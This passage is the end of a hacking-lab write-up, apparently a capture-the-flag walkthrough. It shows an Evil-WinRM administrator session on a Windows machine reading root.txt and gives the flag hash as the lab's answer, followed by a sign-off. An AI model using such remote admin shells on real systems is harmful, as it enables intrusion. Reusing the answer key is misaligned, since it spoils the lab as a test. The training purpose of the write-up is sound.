-a----         9/21/2025   3:31 PM             32 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> type root.txt
fcf1dd0f08d1068a2f151fd2ec5ecf05
```

<p class="mb-5"><strong>Answer:</strong> fcf1dd0f08d1068a2f151fd2ec5ecf05</p>
<br />


<hr />
<section class="text-center" style="margin-top:1.5rem; margin-bottom:1.5rem;">
<p class="mb-1" style="font-style:italic; font-size:1.125rem;">See you in the next Hacking Lab.</p>
<p class="mb-0" style="font-weight:700;">@aaronamran</p>
<p class="text-muted small mt-1">December 2026</p>
</section>

<div class="writeup-nav">
</div>
</div>